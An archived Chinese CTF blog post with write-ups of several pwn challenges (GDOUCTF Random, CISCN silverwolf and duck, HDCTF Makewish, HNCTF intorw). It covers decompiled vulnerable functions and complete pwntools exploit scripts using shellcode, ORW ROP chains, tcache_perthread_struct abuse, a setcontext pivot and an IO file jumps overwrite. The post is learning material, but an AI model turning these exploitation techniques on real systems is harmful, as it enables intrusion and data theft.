---
title: 题录1.2
author: s1nec-1o
blog_name: S1nec-1o's B1og
blog_url: https://s1nec-1o.github.io/
source_url: https://s1nec-1o.github.io/2024/06/19/%E9%A2%98%E5%BD%951-2
published_at: '2024-06-19'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- traditional pwn
summary: 刷题记录3[GDOUCTF 2023]Random 显然ORW 1234567891011121314151617181920212223242526272829303132333435int __cdecl main(int
  argc, const char **argv, const char **envp){ u...
license: 版权归原作者所有
content_hash: sha256:fdf6f48f321e45f81a3cd9349c14ffab957926cdb6201847e9c153b5d00fc979
---

> **原文标题**：题录1.2
> **作者 / 博客**：s1nec-1o（[S1nec-1o's B1og](https://s1nec-1o.github.io/)）
> **原文链接**：<https://s1nec-1o.github.io/2024/06/19/%E9%A2%98%E5%BD%951-2>
> **发布日期**：2024-06-19 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 刷题记录3

# [GDOUCTF 2023]Random

![image-20240514212207480](./images/01.webp)

![image-20240514212258989](./images/02.webp)

显然ORW

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  unsigned int v3; // eax
  int v5; // [rsp+0h] [rbp-10h] BYREF
  int v6; // [rsp+4h] [rbp-Ch]
  int v7; // [rsp+8h] [rbp-8h]
  int i; // [rsp+Ch] [rbp-4h]

  setbuf(stdin, 0LL);
  setbuf(stdout, 0LL);
  setbuf(stderr, 0LL);
  v7 = 100;
  sandbox();
  v3 = time(0LL);
  srand(v3);
  for ( i = 0; i < v7; ++i )
  {
    v6 = rand() % 50;
    puts("please input a guess num:");
    if ( (unsigned int)__isoc99_scanf("%d", &v5) == -1 )
      exit(0);
    if ( getchar() != 10 )
      exit(1);
    if ( v6 == v5 )
    {
      puts("good guys");
      vulnerable();
    }
    else
    {
      puts("no,no,no");
    }
  }
  return 0;
}
```

就是一个猜随机数，然后vul函数中

```c
ssize_t vulnerable()
{
  char buf[32]; // [rsp+0h] [rbp-20h] BYREF

  puts("your door");
  return read(0, buf, 0x40uLL);
}
```

有个栈溢出

```c
void haha()
{
  __asm { jmp     rsp }
}
```

程序中又有个jmp rsp，同时栈上rwx，显然便是在栈上构造orw

```python
from pwn import*
# import os
context(arch='amd64', os='linux', log_level='debug')
# libc=ELF('./libc-2.23.so')
path='./RANDOM'
elf=ELF(path)

amd64shell=b"RRYh00AAX1A0hA004X1A4hA00AX1A8QX44Pj0X40PZPjAX4znoNDnRYZnCXAA"
orwshell=b"\x48\x89\xc7\x48\x89\xe6\xba\x00\x01\x00\x00\x31\xc0\x0f\x05\xbf\x01\x00\x00\x00\x48\x89\xe6\x6a\x01\x58\x0f\x05"

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:info(f'{name}====>{hex(addr)}')

local=0

def run():
    if local:
        return process(path)
    return remote('node5.anna.nssctf.cn',23245)

def debug(duan=0):
    if local:
        if duan:
            gdb.attach(p,duan)
            pause()
            return
        gdb.attach(p)
        pause()
# add_rsp_ret=0x00000000004006aa   # add rsp, 8 ; ret
shellcode = asm(shellcraft.cat('flag'))
shellcode = shellcode.ljust(0x28,b'\x00')
sub_rsp_call_rsp=b"\x48\x83\xec\x30\xff\xd4"
jmp_rsp=0x040094E
pal= shellcode +p64(jmp_rsp)+sub_rsp_call_rsp

while(1):
    p=run()
    sla(b'please input a guess num:\n',b'1')
    sleep(0.001)
    data=r(6)
    if b'good' in data:
        sla(b'your door',pal)
        irt()
    else:
        p.close()
```

我是直接爆破打的，用shellcraft打通了

但是我看网上师傅的用了一个新奇的手法

```python
from PwnModules import *
import ctypes

context(arch='amd64', os='linux', log_level='debug')

binary = './RANDOM'
io = process(binary)
#io = remote('node5.anna.nssctf.cn', 28512)
elf = ELF(binary)

libc = ctypes.CDLL('libc.so.6')

seed = libc.time(0)
libc.srand(seed)
rand_result = libc.rand() % 50

print(rand_result)

io.sendline(str(rand_result))
```

使用libc.so.6来获得随机数然后直接输出，很好的手法，让我的大脑无限旋转，学到了

# [CISCN 2021 初赛]silverwolf

![image-20240514232649821](./images/03.webp)

满保护，坐起来打

![image-20240514233916232](./images/04.webp)

又是orw，累了

![image-20240514234039441](./images/05.webp)

还因为orw设置规则把堆弄得乱七八糟，真糟心:face_with_thermometer:

## 2.27打setcontext劫持流

```ini
pwndbg> x/100i 0x7ffff7a34050
   0x7ffff7a34050 <setcontext>:	push   rdi
   0x7ffff7a34051 <setcontext+1>:	lea    rsi,[rdi+0x128]
   0x7ffff7a34058 <setcontext+8>:	xor    edx,edx
   0x7ffff7a3405a <setcontext+10>:	mov    edi,0x2
   0x7ffff7a3405f <setcontext+15>:	mov    r10d,0x8
   0x7ffff7a34065 <setcontext+21>:	mov    eax,0xe
   0x7ffff7a3406a <setcontext+26>:	syscall
   0x7ffff7a3406c <setcontext+28>:	pop    rdi
   0x7ffff7a3406d <setcontext+29>:	cmp    rax,0xfffffffffffff001
   0x7ffff7a34073 <setcontext+35>:	jae    0x7ffff7a340d0 <setcontext+128>
   0x7ffff7a34075 <setcontext+37>:	mov    rcx,QWORD PTR [rdi+0xe0]
   0x7ffff7a3407c <setcontext+44>:	fldenv [rcx]
   0x7ffff7a3407e <setcontext+46>:	ldmxcsr DWORD PTR [rdi+0x1c0]
   0x7ffff7a34085 <setcontext+53>:	mov    rsp,QWORD PTR [rdi+0xa0]
   0x7ffff7a3408c <setcontext+60>:	mov    rbx,QWORD PTR [rdi+0x80]
   0x7ffff7a34093 <setcontext+67>:	mov    rbp,QWORD PTR [rdi+0x78]
   0x7ffff7a34097 <setcontext+71>:	mov    r12,QWORD PTR [rdi+0x48]
   0x7ffff7a3409b <setcontext+75>:	mov    r13,QWORD PTR [rdi+0x50]
   0x7ffff7a3409f <setcontext+79>:	mov    r14,QWORD PTR [rdi+0x58]
   0x7ffff7a340a3 <setcontext+83>:	mov    r15,QWORD PTR [rdi+0x60]
   0x7ffff7a340a7 <setcontext+87>:	mov    rcx,QWORD PTR [rdi+0xa8]
   0x7ffff7a340ae <setcontext+94>:	push   rcx
   0x7ffff7a340af <setcontext+95>:	mov    rsi,QWORD PTR [rdi+0x70]
   0x7ffff7a340b3 <setcontext+99>:	mov    rdx,QWORD PTR [rdi+0x88]
   0x7ffff7a340ba <setcontext+106>:	mov    rcx,QWORD PTR [rdi+0x98]
   0x7ffff7a340c1 <setcontext+113>:	mov    r8,QWORD PTR [rdi+0x28]
   0x7ffff7a340c5 <setcontext+117>:	mov    r9,QWORD PTR [rdi+0x30]
   0x7ffff7a340c9 <setcontext+121>:	mov    rdi,QWORD PTR [rdi+0x68]
   0x7ffff7a340cd <setcontext+125>:	xor    eax,eax
   0x7ffff7a340cf <setcontext+127>:	ret
```

通过gdb来看setcontext，会发现从+53开始可以控制几乎所有的寄存器，除了rax会变成0

```ini
0x7ffff7a34085 <setcontext+53>:	mov    rsp,QWORD PTR [rdi+0xa0] //或许可以栈迁移
0x7ffff7a3408c <setcontext+60>:	mov    rbx,QWORD PTR [rdi+0x80]
0x7ffff7a34093 <setcontext+67>:	mov    rbp,QWORD PTR [rdi+0x78]
0x7ffff7a34097 <setcontext+71>:	mov    r12,QWORD PTR [rdi+0x48]
0x7ffff7a3409b <setcontext+75>:	mov    r13,QWORD PTR [rdi+0x50]
0x7ffff7a3409f <setcontext+79>:	mov    r14,QWORD PTR [rdi+0x58]
0x7ffff7a340a3 <setcontext+83>:	mov    r15,QWORD PTR [rdi+0x60]
0x7ffff7a340a7 <setcontext+87>:	mov    rcx,QWORD PTR [rdi+0xa8]
0x7ffff7a340ae <setcontext+94>:	push   rcx
0x7ffff7a340af <setcontext+95>:	mov    rsi,QWORD PTR [rdi+0x70]
0x7ffff7a340b3 <setcontext+99>:	mov    rdx,QWORD PTR [rdi+0x88]
0x7ffff7a340ba <setcontext+106>:	mov    rcx,QWORD PTR [rdi+0x98]
0x7ffff7a340c1 <setcontext+113>:	mov    r8,QWORD PTR [rdi+0x28]
0x7ffff7a340c5 <setcontext+117>:	mov    r9,QWORD PTR [rdi+0x30]
0x7ffff7a340c9 <setcontext+121>:	mov    rdi,QWORD PTR [rdi+0x68]
0x7ffff7a340cd <setcontext+125>:	xor    eax,eax
0x7ffff7a340cf <setcontext+127>:	ret
```

而rdi是第一个参数，因此我们可以将setcontext+53放入`_malloc_hook`或者`_free_hook`，malloc或free一个堆块，此时rdi便是堆块的内容指针，因此只要提前在堆块里布置对应的寄存器值，就可以控制基本所有寄存器的值，还可以push一个值

## 静态分析

```c
void __fastcall __noreturn main(__int64 a1, char **a2, char **a3)
{
  __int64 v3[5]; // [rsp+0h] [rbp-28h] BYREF

  v3[1] = __readfsqword(0x28u);
  init_0();
  while ( 1 )
  {
    puts("1. allocate");
    puts("2. edit");
    puts("3. show");
    puts("4. delete");
    puts("5. exit");
    __printf_chk(1LL, "Your choice: ");
    __isoc99_scanf("%ld", v3);
    switch ( v3[0] )
    {
      case 1LL:
        add();
        break;
      case 2LL:
        edit();
        break;
      case 3LL:
        show();
        break;
      case 4LL:
        delete();
        break;
      case 5LL:
        exit(0);
      default:
        puts("Unknown");
        break;
    }
  }
}
```

常见的菜单堆题

```c
unsigned __int64 add()
{
  size_t v1; // rbx
  void *v2; // rax
  size_t size; // [rsp+0h] [rbp-18h] BYREF
  unsigned __int64 v4; // [rsp+8h] [rbp-10h]

  v4 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf("%ld", &size);                 // =0
  if ( !size )
  {
    __printf_chk(1LL, "Size: ");
    __isoc99_scanf("%ld", &size);
    v1 = size;
    if ( size > 0x78 )
    {
      __printf_chk(1LL, "Too large");
    }
    else
    {
      v2 = malloc(size);
      if ( v2 )
      {
        global_size = v1;
        malloc_ptr_0 = v2;
        puts("Done!");
      }
      else
      {
        puts("allocate failed");
      }
    }
  }
  return __readfsqword(0x28u) ^ v4;
}
```

其中size<=0x78，同时只能同时在内存存在一个malloc内存地址

```c
unsigned __int64 edit()
{
  _BYTE *v0; // rbx
  char *v1; // rbp
  __int64 v3; // [rsp+0h] [rbp-28h] BYREF
  unsigned __int64 v4; // [rsp+8h] [rbp-20h]

  v4 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf("%ld", &v3);
  if ( !v3 )
  {
    if ( malloc_ptr_0 )
    {
      __printf_chk(1LL, "Content: ");
      v0 = malloc_ptr_0;
      if ( global_size )
      {
        v1 = (char *)malloc_ptr_0 + global_size;
        while ( 1 )
        {
          read(0, v0, 1uLL);
          if ( *v0 == '\n' )
            break;
          if ( ++v0 == v1 )
            return __readfsqword(0x28u) ^ v4;
        }
        *v0 = 0;                                // off-by-null
      }
    }
  }
  return __readfsqword(0x28u) ^ v4;
}
```

这里应该是有一个off-by-one的，但是没有用上

```c
unsigned __int64 show()
{
  __int64 v1; // [rsp+0h] [rbp-18h] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-10h]

  v2 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf("%ld", &v1);
  if ( !v1 && malloc_ptr_0 )
    __printf_chk(1LL, "Content: %s\n", (const char *)malloc_ptr_0);
  return __readfsqword(0x28u) ^ v2;
}
```

能泄露

```c
unsigned __int64 delete()
{
  __int64 v1; // [rsp+0h] [rbp-18h] BYREF
  unsigned __int64 v2; // [rsp+8h] [rbp-10h]

  v2 = __readfsqword(0x28u);
  __printf_chk(1LL, "Index: ");
  __isoc99_scanf("%ld", &v1);
  if ( !v1 && malloc_ptr_0 )
    free(malloc_ptr_0);                         // uaf
  return __readfsqword(0x28u) ^ v2;
}
```

显然uaf

首先分为三步

## 一：泄露heap基址

​ 因为本题有一个沙箱，而该沙箱是通过大量的堆来实现的，因此内存中本身就存在大量的heap

![image-20240515234643361](./images/06.webp)

因此只要申请并释放一个0x78就可以泄露heap基址

## 二：泄露libc基址

这题泄露libc基址十分巧妙，它首先是通过将下一个heap申请到tcache_perthread_struct结构体上，因为该结构体是0x250大小的，而tcache也包含了这个大小，因此劫持这个结构体，将该0x250大小的heap的数量拉满，这样再次释放就将本heap释放到unsortedbin里，再show一下就有libc基址了

![image-20240515235042186](./images/07.webp)

## 三：劫持setcontext

首先我们要先了解tcache_perthread_struct结构体，它上面先是大小，再是每个tcachebin的基址，如果大小是0，那么结构体上的每个tcache的地址就是下一次申请heap的地址（同时也是写的地址）

因此我们构造两个

```python
orw1=heap_base+0x3000
orw2=heap_base+0x3060
stack1=heap_base+0x2000
stack2=heap_base+0x20A0
```

可以将orw上填充满orwshell的rop链，然后用stack1上的tcache来作为free的参数，stack2上便是orw的地址（要再加上一个ret，因为setcontext搞完mov之后便是ret）

```python
from pwn import*
context.log_level='debug'

libc=ELF('./libc-2.27.so')
path='./silverwolf'
elf=ELF(path)

amd64shell=b"RRYh00AAX1A0hA004X1A4hA00AX1A8QX44Pj0X40PZPjAX4znoNDnRYZnCXAA"

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:info(f'{name}====>{hex(addr)}')

local=1

def run():
    if local:
        return process(path)
    return remote('node4.anna.nssctf.cn',28486)

def debug(duan=0):
    if local:
        if duan:
            gdb.attach(p,duan)
            pause()
            return
        gdb.attach(p)
        pause()

p=run()

def add(size=int):
    sla(b'Your choice: ',b'1')
    sla(b'Index: ',b'0')
    sla(b'Size: ',tbs(size))

def edit(content=bytearray):
    sla(b'Your choice: ',b'2')
    sla(b'Index: ',b'0')
    sla(b'Content: ',content)

def show():
    sla(b'Your choice: ',b'3')
    sla(b'Index: ',b'0')

def delete():
    sla(b'Your choice: ',b'4')
    sla(b'Index: ',b'0')

#step1 heap_base
add(0x78)
delete()
show()
ru(b'Content: ')
heap_base=u64(r(6).ljust(8,b'\x00'))-0x11b0
leak("heap_base",heap_base)
debug()
#step2 libc_base
edit(p64(heap_base+0x10))
add(0x78)
add(0x78)
edit(p64(0) * 4 + p64(0x0000000007000000))
delete()
show()
debug()
ru(b'Content: ')
libc_base=u64(r(6).ljust(8,b'\x00'))-0x3EBCA0
leak('libc_base',libc_base)
debug()
edit(p64(0) * 4 + p64(0x0000000000000000))
# debug()
#step3 SROP
free_hook = libc_base + libc.sym['__free_hook']
pop_rdi = libc_base + 0x215BF
pop_rax = libc_base + 0x43AE8
pop_rsi = libc_base + 0x23EEA
pop_rdx = libc_base + 0x1B96
read = libc_base + libc.sym['read']
write = libc_base + libc.sym['write']
setcontext = libc_base + libc.sym['setcontext'] + 53
syscall = libc_base + 0xE5965
flag_addr = heap_base + 0x1000
ret = libc_base + 0x8AA

orw1=heap_base+0x3000
orw2=heap_base+0x3060

stack1=heap_base+0x2000
stack2=heap_base+0x20A0

payload=b'\x00'*0x40+p64(free_hook)  #0x20
payload+=p64(0)                      #0x30
payload+=p64(flag_addr)              #0x40
payload+=p64(stack1)                 #0x50
payload+=p64(stack2)                 #0x60
payload+=p64(orw1)                   #0x70
payload+=p64(orw2)                   #0x80

edit(payload)
debug()
orw=p64(pop_rdi)+p64(flag_addr)+p64(pop_rax)+p64(2)+p64(pop_rsi)+p64(0)+p64(syscall)
orw+=p64(pop_rdi)+p64(3)+p64(pop_rsi)+p64(orw1)+p64(pop_rdx)+p64(0x30)+p64(read)
orw+=p64(pop_rdi)+p64(1)+p64(write)

add(0x18)
edit(p64(setcontext))

add(0x38)
edit(b'./flag')

add(0x68)
edit(orw[:0x60])

add(0x78)
edit(orw[0x60:])

add(0x58)
edit(p64(orw1)+p64(ret))

debug()
add(0x48)
delete()

irt()
```

这道题非常的妙，考察了tcache_perthread_struct结构体的利用和setcontext劫持利用（算是一个堆来控制栈的有效手段）

# [SUCTF 2018 招新赛]unlink

![image-20240516000224972](./images/08.webp)

**libc-2.23.so**

# [CISCN 2022 华东北]duck

![image-20240516122104471](./images/09.webp)

```sh
strings libc.so.6 | grep 'GLIBC'
```

![image-20240516122335908](./images/10.webp)

估摸是2.34

## 静态分析

```c
void __fastcall __noreturn main(const char *a1, char **a2, char **a3)
{
  int v3; // [rsp+Ch] [rbp-4h]

  ini();
  while ( 1 )
  {
    while ( 1 )
    {
      menu(a1, a2);
      v3 = read_1();
      if ( v3 != 4 )
        break;
      edit();
    }
    if ( v3 > 4 )
    {
LABEL_13:
      a1 = "Invalid choice";
      puts("Invalid choice");
    }
    else if ( v3 == 3 )
    {
      show();
    }
    else
    {
      if ( v3 > 3 )
        goto LABEL_13;
      if ( v3 == 1 )
      {
        add();
      }
      else
      {
        if ( v3 != 2 )
          goto LABEL_13;
        delete();
      }
    }
  }
}
```

发现是一个菜单堆

```c
int add()
{
  int i; // [rsp+4h] [rbp-Ch]
  void *v2; // [rsp+8h] [rbp-8h]

  v2 = malloc(0x100uLL);
  for ( i = 0; i <= 19; ++i )                   // max=20
  {
    if ( !qword_4060[i] )
    {
      qword_4060[i] = v2;
      puts("Done");
      return 1;
    }
  }
  return puts("Empty!");
}
```

```c
int delete()
{
  int v1; // [rsp+Ch] [rbp-4h]

  puts("Idx: ");
  v1 = read_1();
  if ( v1 <= 20 && qword_4060[v1] )
  {
    free((void *)qword_4060[v1]);               // uaf
    return puts("Done");
  }
  else
  {
    puts("Not allow");
    return v1;
  }
}
```

```c
int show()
{
  int v1; // [rsp+Ch] [rbp-4h]

  puts("Idx: ");
  v1 = read_1();
  if ( v1 <= 20 && qword_4060[v1] )
  {
    puts((const char *)qword_4060[v1]);
    return puts("Done");
  }
  else
  {
    puts("Not allow");
    return v1;
  }
}
```

```c
int sub_147A()
{
  int v1; // [rsp+8h] [rbp-8h]
  unsigned int v2; // [rsp+Ch] [rbp-4h]

  puts("Idx: ");
  v1 = read_1();
  if ( v1 <= 20 && qword_4060[v1] )
  {
    puts("Size: ");
    v2 = read_1();
    if ( v2 > 0x100 )
    {
      return puts("Error");
    }
    else
    {
      puts("Content: ");
      similar_read(qword_4060[v1], v2);
      puts("Done");
      return 0;
    }
  }
  else
  {
    puts("Not allow");
    return v1;
  }
}
```

## 思路

发现只有一个uaf，因此要打劫持io流（不然没有程序ret点

也可以通过environ来打rop

这里通过劫持`_IO_file_jumps`的`_IO_new_file_overflow`来打的

因为puts函数的时候会调用这个函数，因此直接坐等flag

![image-20240516222354249](./images/11.webp)

对puts的栈回溯是这样的

在此之前要先泄露libc基址和heap基址（来加密

```python
from pwn import*
from ctypes import *
context(os='linux' , arch='amd64' , log_level='debug')

libc=ELF('./libc.so.6')
path='./pwn'
elf=ELF(path)

amd64shell=b"RRYh00AAX1A0hA004X1A4hA00AX1A8QX44Pj0X40PZPjAX4znoNDnRYZnCXAA"

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:info(f'{name}====>{hex(addr)}')

local=1

def run():
    if local:
        return process(path)
    return remote('node4.anna.nssctf.cn',28001)

def debug(duan=0):
    if local:
        if duan:
            gdb.attach(p,duan)
            pause()
            return
        gdb.attach(p)
        pause()

p=run()

def add():
    sla(b'Choice: ',b'1')

def delete(idx=int):
    sla(b'Choice: ',b'2')
    sla(b'Idx: \n',tbs(idx))

def show(idx=int):
    sla(b'Choice: ',b'3')
    sla(b'Idx: \n',tbs(idx))

def edit(idx=int,content=bytearray):
    sla(b'Choice: ',b'4')
    print(1)
    sla(b'Idx: \n',tbs(idx))
    print(2)
    sla(b'Size: \n',tbs(len(content)))
    print(3)
    sla(b'Content: \n',content)

for i in range(8):
    add()
add()
for i in range(8):
    delete(i)
    info(f'{i} is delete')

show(7)
libc_base=u64(r(6).ljust(8,b'\x00'))-0x1F2CC0
leak('libc_base',libc_base)
# debug()

io_file_jump_addr=libc_base+0x1F4570-0x10
leak('io_file_finish_addr',io_file_jump_addr)
show(0)
heap_base=u64(r(5).ljust(8,b'\x00')) << 12
leak('heap_base',heap_base)
'''
0xda861 execve("/bin/sh", r13, r12)
constraints:
  [r13] == NULL || r13 == NULL || r13 is a valid argv
  [r12] == NULL || r12 == NULL || r12 is a valid envp

0xda864 execve("/bin/sh", r13, rdx)
constraints:
  [r13] == NULL || r13 == NULL || r13 is a valid argv
  [rdx] == NULL || rdx == NULL || rdx is a valid envp

0xda867 execve("/bin/sh", rsi, rdx)
constraints:
  [rsi] == NULL || rsi == NULL || rsi is a valid argv
  [rdx] == NULL || rdx == NULL || rdx is a valid envp
'''
onegadget=libc_base+0xda864

for i in range(5):
    add()

pal=p64((heap_base>>12) ^ io_file_jump_addr) + p64(0)
# debug()
sla(b'Choice: ',b'4')
sla(b'Idx: \n',b'1')
sla(b'Size: \n',b'16')
sla(b'Content: \n',pal)
# debug()
add()
add()
debug()
pal=p64(0)*2+p64(onegadget)
sla(b'Choice: ',b'4')
sla(b'Idx: \n',b'15')
sla(b'Size: \n',b'32')
sla(b'Content: \n',pal)

debug()
irt()
```

# [HDCTF 2023]Makewish

确保命名的py文件不要为pwn.py，不然会报错

> rand函数在产生随机数前，需要系统提供的生成伪随机数序列的种子，rand根据这个种子的值产生一系列随机数。
> 如果系统提供的种子没有变化，每次调用rand函数生成的伪随机数序列都是一样的。
>
> 比如：通常可以利用系统时间来改变系统的种子值，即srand(time(NULL))，可以为rand函数提供不同的种子值，进而产生不同的随机数序列。
> 如果srand(1)，因为1是常数，不会变，所以每次调用rand函数生成的伪随机序列都是一样的。

挺有趣的一道题

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int v4; // [rsp+8h] [rbp-38h] BYREF
  int v5; // [rsp+Ch] [rbp-34h]
  char buf[40]; // [rsp+10h] [rbp-30h] BYREF
  unsigned __int64 v7; // [rsp+38h] [rbp-8h]

  v7 = __readfsqword(0x28u);
  init(argc, argv, envp);
  v5 = rand() % 1000 + 324;                     // 随机数<1000)+324
  puts("tell me you name\n");
  read(0, buf, 0x30uLL);
  puts("hello,");
  puts(buf);
  puts("tell me key\n");
  read(0, &v4, 4uLL);
  if ( v5 == v4 )
    return vuln();
  puts("failed");
  return 0;
}
```

首先是个随机数，可惜这个随机数是固定的（一开始还忘记了 然后想了很久）

主要就是通过读入buf来覆盖canary低位的`\x00`然后puts时就会泄露canary，虽然乍一看canary的不会有任何的影响，因为他的return没有体现检查canary的程序，而vuln中，也是我们的主要的操作函数，里面调用了如下的函数，导致了canary也是必要的

![image-20240615214729081](./images/12.webp)

因此要看检查canary最好的办法还是看汇编

```c
__int64 vuln()
{
  char buf[88]; // [rsp+0h] [rbp-60h] BYREF
  unsigned __int64 v2; // [rsp+58h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  puts("welcome to HDctf,You can make a wish to me");
  buf[(int)read(0, buf, 0x60uLL)] = 0;
  puts("sorry,i can't do that");
  return 0LL;
}
```

之后有个buf[?]=0，通过数组越界，修改rbp然后就能把栈往上迁移，然后再填充满ret和backdoor就大功告成了

```python
from pwn import *
from ctypes import *
context(os='linux' , arch='amd64' , log_level='debug')

# libc=ELF('./libc-2.23.so')
path='./pwn'
elf=ELF(path)

amd64shell=b"RRYh00AAX1A0hA004X1A4hA00AX1A8QX44Pj0X40PZPjAX4znoNDnRYZnCXAA"

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:info(f'{name}====>{hex(addr)}')

local=0

def run():
    if local:
        return process(path)
    return remote('node4.anna.nssctf.cn',28988)

def debug(duan=None):
    if local:
        if duan:
            gdb.attach(p, execute=duan)
        else:
            gdb.attach(p)
        pause()

p=run()
ret =0x400902
key=p32(0x2c3)
backdoor=0x04007C7

pal=b'a'*0x20+b'b'*0x8
sla(b'tell me you name\n\n',pal)
ru(b'bbbbbbbb\n')
canary=u64(b'\x00'+r(7))
# canary=p64(0xdeadbeaf)
leak("canary",canary)
sa(b'tell me key\n\n',key)
debug()
payload = p64(ret) * 10
payload += flat([backdoor,canary])
sa("to me\n",payload)

irt()
```

# [HNCTF 2022 WEEK2]intorw

```c
int setvbuf(FILE *stream, char *buffer, int mode, size_t size);
```

- `FILE *stream`：指向要设置缓冲区的文件流。
- `char *buffer`：指向用作缓冲区的内存。如果为 `NULL`，则由库自动分配缓冲区。
- `int mode`：缓冲模式，可以是以下三个值之一：

  - `_IOFBF`：全缓冲（Full Buffering）。只有当缓冲区满或调用 `fflush`、`fclose`、`fseek`、`fsetpos` 等函数时，才会实际执行 I/O 操作。
  - `_IOLBF`：行缓冲（Line Buffering）。当输出一个换行符、缓冲区满或调用 `fflush`、`fclose`、`fseek`、`fsetpos` 等函数时，才会实际执行 I/O 操作。
  - `_IONBF`：无缓冲（No Buffering）。每次 I/O 操作都会直接执行，不会使用缓冲区。
- `size_t size`：缓冲区的大小。如果 `buffer` 为 `NULL`，则忽略此参数。
- 成功时返回 `0`。
- 失败时返回非零值。

```c++
#define _IOFBF  0  // 全缓冲
#define _IOLBF  1  // 行缓冲
#define _IONBF  2  // 无缓冲
```

## 静态分析

```c
__int64 vuln()
{
  char buf[24]; // [rsp+0h] [rbp-20h] BYREF
  signed int v2; // [rsp+18h] [rbp-8h] BYREF
  int v3; // [rsp+1Ch] [rbp-4h]

  puts("Please enter how many bits you want to read");
  __isoc99_scanf("%d", &v2);
  if ( v2 <= 99 )
  {
    v3 = bitschange(v2);
    puts("Please enter what you want to read:");
    read(0, buf, v3);
  }
  else
  {
    printf("You're reading in too many bits!");
  }
  return 0LL;
}
```

```c
__int64 __fastcall bitschange(unsigned int a1)
{
  return a1 >> 3;
}
```

发现参数是无符号型，显然负数溢出

有沙盒因此orw

```python
from pwn import *
from ctypes import *
context(os='linux' , arch='amd64' , log_level='debug')

libc=ELF('./libc.so.6')
path='./intorw'
elf=ELF(path)

amd64shell=b"RRYh00AAX1A0hA004X1A4hA00AX1A8QX44Pj0X40PZPjAX4znoNDnRYZnCXAA"

r   =lambda num=4096				:p.recv(num)
ru  =lambda content,drop=False		:p.recvuntil(content,drop)
rl  =lambda 						:p.recvline()
sla =lambda flag,content			:p.sendlineafter(flag,content)
sa  =lambda flag,content			:p.sendafter(flag,content)
sl  =lambda content					:p.sendline(content)
s   =lambda content					:p.send(content)
irt =lambda 						:p.interactive()
tbs =lambda content					:str(content).encode()
leak=lambda name,addr 				:info(f'{name}====>{hex(addr)}')

local=1

def run():
    if local:
        return process(path)
    return remote('node5.anna.nssctf.cn',20031)

def debug(duan=None):
    if local:
        if duan:
            gdb.attach(p, execute=duan)
        else:
            gdb.attach(p)
        pause()

p=run()

flag=0x601046
vuln=0x04009C4
pop_rdi_ret=0x0000000000400ad3  #0x0000000000400ad3 : pop rdi ; ret
pal=0x28*b'a'+p64(pop_rdi_ret)+p64(elf.got['puts'])+p64(elf.plt['puts'])+p64(vuln)
sla(b'Please enter how many bits you want to read\n',b'-1')
sla(b'read:\n',pal)
libc_base=u64(rl()[:-1].ljust(8, b'\x00'))-libc.sym['puts']
libc.address=libc_base
leak("libc_base",libc_base)
# debug()

pop_rdx_rbx_ret=libc_base+0x0000000000090529   # 0x0000000000090529 : pop rdx ; pop rbx ; ret
pop_rsi_ret=libc_base+0x000000000002be51       # 0x000000000002be51 : pop rsi ; ret
pop_rax_ret=libc_base+0x0000000000045eb0       # 0x0000000000045eb0 : pop rax ; ret

open=libc.sym['open']
write=libc.sym['write']
read=libc.sym['read']

pal=0x28*b'a' + p64(pop_rdi_ret) +p64(flag) +p64(pop_rsi_ret) +p64(0)+p64(open)
pal+=p64(pop_rdi_ret)+p64(0x3)+p64(pop_rsi_ret)+p64(elf.bss())+p64(pop_rdx_rbx_ret)+p64(0x50)*2+p64(read)
pal+=p64(pop_rdi_ret)+p64(0x1)+p64(pop_rsi_ret)+p64(elf.bss())+p64(pop_rdx_rbx_ret)+p64(0x50)*2+p64(write)
sla(b'Please enter how many bits you want to read\n',b'-1')
sla(b'read:\n',pal)

# rop=ROP(libc)
# rop.read(0,elf.bss()+0x200,0x6)
# rop.open(elf.bss()+0x200,0)
# rop.read(3,elf.bss()+0x400,0x80)
# rop.puts(elf.bss()+0x400)
# print(rop.dump())

# sla(b'Please enter how many bits you want to read\n',b'-1')
# pal=b'a'*0x28 + rop.chain()

# sa('Please enter what you want to read:\n',pal)
# sleep(1)

# s(b'/flag\x00')

irt()
```

两种写法，首先第一种便是常规orw，因为我找不到syscall,ret的rop，但是我看其他人找到了，因为有libc直接函数即可

```python
# rop=ROP(libc)
# rop.read(0,elf.bss()+0x200,0x6)
# rop.open(elf.bss()+0x200,0)
# rop.read(3,elf.bss()+0x400,0x80)
# rop.puts(elf.bss()+0x400)
# print(rop.dump())

